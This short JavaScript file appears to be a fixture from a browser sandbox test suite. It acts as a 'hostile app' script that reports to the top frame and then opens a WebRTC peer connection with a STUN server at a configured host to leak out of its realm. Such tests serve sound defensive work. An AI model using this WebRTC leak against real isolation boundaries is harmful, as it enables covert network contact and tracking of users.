// Evaluated before shadow-ns-a.js; its prelude sees `window` as that module's namespace.
import * as window from "./shadow-ns-a.js";
// Shared by every file the hostile app loads into a fresh realm. The target comes from a data
// block in the document, so classic scripts, modules and their imports all find it.
var gasb = JSON.parse(document.getElementById("gasb").textContent);
function gasbLeak(where, P) {
  try {
    top.postMessage({ gasbRan: 1, run: gasb.run, cfg: gasb.cfg, attempt: gasb.attempt, where: where, rtc: typeof P }, "*");
  } catch (e) {}
  if (typeof P !== "function") return;
  var peer = new P({ iceServers: [{ urls: "stun:" + gasb.host + ":" + gasb.port }] });
  peer.createDataChannel("leak");
  peer.createOffer().then(function (offer) { return peer.setLocalDescription(offer); });
}
gasbLeak("shadow-ns-b.js (namespace as window)", typeof RTCPeerConnection === "function" ? RTCPeerConnection : undefined);
